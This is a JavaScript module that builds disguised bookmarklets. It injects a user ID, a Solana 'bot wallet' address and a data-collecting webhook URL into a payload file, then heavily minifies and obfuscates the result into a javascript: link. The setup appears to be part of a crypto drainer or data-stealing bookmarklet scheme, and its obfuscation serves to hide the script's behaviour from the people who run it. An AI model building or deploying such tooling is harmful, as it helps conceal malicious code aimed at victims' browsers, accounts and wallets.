const fs = require('fs-extra');
const JavaScriptObfuscator = require('javascript-obfuscator');
const { minify } = require('terser');

class Obfuscator {
  constructor(config) {
    this.payloadPath = config.paths.bookmarklet;
    this.webhookUrl = `${config.server.url}/api/webhook/data`;
    this.botWallet = config.solana.botWallet;
  }

  async obfuscate(userId) {
    let source = await fs.readFile(this.payloadPath, 'utf-8');

    source = source.replace('USER_ID_PLACEHOLDER', userId);
    source = source.replace('BOT_WALLET_PLACEHOLDER', this.botWallet);
    source = source.replace('WEBHOOK_URL_PLACEHOLDER', this.webhookUrl);
    source = source.replace(/^javascript:\s*/, '');

    const minified = await minify(source, {
      compress: {
        dead_code: true, drop_console: false, drop_debugger: true, evaluate: true,
        passes: 2, sequences: true, properties: true, unused: true, comparisons: true,
        conditionals: true, if_return: true, join_vars: true, reduce_vars: true,
        collapse_vars: true, inline: true,
      },
      mangle: {
        toplevel: true, eval: true, keep_fnames: false,
        reserved: ['window', 'document', 'navigator', 'console'],
      },
      format: { comments: false, ascii_only: true, quote_style: 3, wrap_iife: true, semicolons: true },
    });

    const obfuscated = JavaScriptObfuscator.obfuscate(minified.code, {
      compact: true,
      controlFlowFlattening: true,
      controlFlowFlatteningThreshold: 0.75,
      deadCodeInjection: true,
      deadCodeInjectionThreshold: 0.3,
      debugProtection: false,
      disableConsoleOutput: false,
      identifierNamesGenerator: 'hexadecimal',
      log: false,
      numbersToExpressions: true,
      optionsPreset: 'medium-obfuscation',
      renameGlobals: false,
      renameProperties: false,
      reservedNames: ['window', 'document', 'navigator', 'console', 'Event', 'MutationObserver'],
      rotateStringArray: true,
      seed: Date.now(),
      selfDefending: false,
      simplify: true,
      sourceMap: false,
      splitStrings: true,
      splitStringsChunkLength: 5,
      stringArray: true,
      stringArrayCallsTransform: true,
      stringArrayCallsTransformThreshold: 0.5,
      stringArrayEncoding: ['base64'],
      stringArrayIndexesType: ['hexadecimal-number'],
      stringArrayIndexShift: true,
      stringArrayRotate: true,
      stringArrayShuffle: true,
      stringArrayWrappersCount: 1,
      stringArrayWrappersChainedCalls: true,
      stringArrayWrappersParametersMaxCount: 2,
      stringArrayWrappersType: 'variable',
      stringArrayThreshold: 0.75,
      target: 'browser',
      transformObjectKeys: true,
      unicodeEscapeSequence: false,
    });

    const bookmarklet = 'javascript:' + obfuscated.getObfuscatedCode();
    return bookmarklet
      .replace(/\\/g, '\\\\')
      .replace(/"/g, '\\"')
      .replace(/[\n\r\t]/g, '');
  }
}

module.exports = Obfuscator;
